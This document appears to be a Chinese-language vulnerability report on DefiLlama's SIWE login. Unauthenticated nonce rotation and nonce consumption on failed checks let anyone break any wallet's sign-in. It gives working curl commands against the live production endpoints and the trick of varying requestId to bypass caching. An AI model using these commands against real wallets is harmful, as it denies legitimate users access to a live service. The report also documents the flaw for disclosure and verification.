# DefiLlama features.llama.fi / auth.llama.fi：未认证 /nonce 轮换 → 任意地址 SIWE 登录 DoS

## 一句话
`GET /nonce?address=<任意地址>&requestId=<uuid>` 免鉴权签发；服务端**每地址只保留最新一个** active nonce，且**校验失败也消费**。攻击者换 requestId 连取 nonce 即可作废受害者手中的 SIWE 消息，打断指定钱包登录（DoS，非接管）。

## 前置条件
- 无需任何账号 / 会话 / Cookie / API key。
- 只需要目标钱包地址（SIWE 的 address 本来就是公开信息）。
- 直连：`curl --noproxy '*'`（本地代理会改写头并干扰 CF 缓存判定）。
- 拿得到该地址的签名仅用于「验证受害者侧被拒」，攻击本身不需要任何私钥。

## 入口
- `https://features.llama.fi/nonce?address={address}&requestId={uuid}`
- `https://auth.llama.fi/nonce?address={address}&requestId={uuid}`（同构）
- 校验：`POST https://features.llama.fi/eth-auth`，`Origin: https://defillama.com`，JSON
  `{"message": "<SIWE>", "signature": "<0x...>", "address": "0x...", "issuedAt": "...", "source": "web"}`

## 复现步骤

### 0) 基线：未认证即可签发
```bash
ADDR=0x<TARGET_ADDRESS>
curl -sS --noproxy '*' -D- "https://features.llama.fi/nonce?address=$ADDR&requestId=$(uuidgen)"
# 200，body 形如 <64 hex>
```
判据：无 Authorization / Cookie 也返回 nonce。

### 1) 单槽轮换：N2 顶掉 N1
```bash
N1=$(curl -sS --noproxy '*' "https://features.llama.fi/nonce?address=$ADDR&requestId=$(uuidgen)")
N2=$(curl -sS --noproxy '*' "https://features.llama.fi/nonce?address=$ADDR&requestId=$(uuidgen)")
# N1 != N2
```
用自有私钥对含 N1 的 SIWE 消息签名后提交：
```bash
curl -sS --noproxy '*' -X POST https://features.llama.fi/eth-auth \
  -H 'Origin: https://defillama.com' -H 'Content-Type: application/json' \
  -d '{"message":"<N1 的 SIWE>","signature":"<合法签名>","address":"'$ADDR'","issuedAt":"<iso>","source":"web"}'
# 401 {"error":"Invalid Ethereum signature."}   ← 签名本身合法，失败原因是 nonce 已被轮换
```
对 N2 同样签名提交 → 通过签名/域校验；若该地址未注册，落到
`404 {"error":"No account was registered with this wallet address"}`（这已经是「nonce 有效」的正面证据）。

### 2) 失败提交也消费 nonce（放大 DoS 能力）
```bash
# 故意把合法签名的 v 改成 1
curl ... -d '{"message":"<N2 SIWE>","signature":"<v=1 的错误签名>", ...}'
# 500 {"error":"Authentication failed"}
# 随后用原正确签名、同一 N2 再提交：
# 401 {"error":"Invalid or expired nonce."}   ← 失败一次就把 nonce 烧掉了
```

### 3) 两入口共享同一 nonce 存储
把 features 签发的 nonce 提交到 `auth.llama.fi/eth-auth`（及反向）均返回 404，
说明两主机读写同一份 per-address nonce，暴露面不止一个域名。

## 判据汇总
| 观测 | 含义 |
|---|---|
| 无凭据 `GET /nonce` → 200 + 64hex | 任意地址可被签发 / 轮换 |
| 同地址 N1、N2 先后签发后，N1 签名被 401 拒 | 单槽、只保留最新 |
| 错误签名提交后原正确签名同 nonce → 401 expired | 失败提交也消费 |
| 交叉主机提交均 404 | 共享 nonce 存储 |

## 证伪条件（任一成立即判否）
- 同一地址多个并发 nonce 均可使用（多槽池）。
- 校验失败不消费 nonce。
- `/nonce` 对任意/非注册地址返回 401 或要求鉴权。

## 坑
- **CF 边缘缓存按完整 URL 分键**（含 requestId）：重复同一个 URL 会命中缓存返回同一个 nonce（hit），必须换 requestId 才 MISS 并生成新 nonce。这也是攻击侧「低成本」的来源。
- 不要把 404 "No account was registered" 误判为失败——那说明签名与域校验已通过，只是该地址没有账户。
- 同域群的 `mcp.defillama.com` 是**另一套**实现，其 SIWE 验签与 nonce 单次使用均正确（阴性，见 kb#43610），结论不可外推。

## 影响与边界
- 影响：仅针对指定地址的登录可用性（low）。攻击者拿不到任何会话，无法冒充受害者。
- 若目标把钱包登录用于资金/关键操作的门禁，短时 DoS 仍可造成业务中断或与社工组合使用。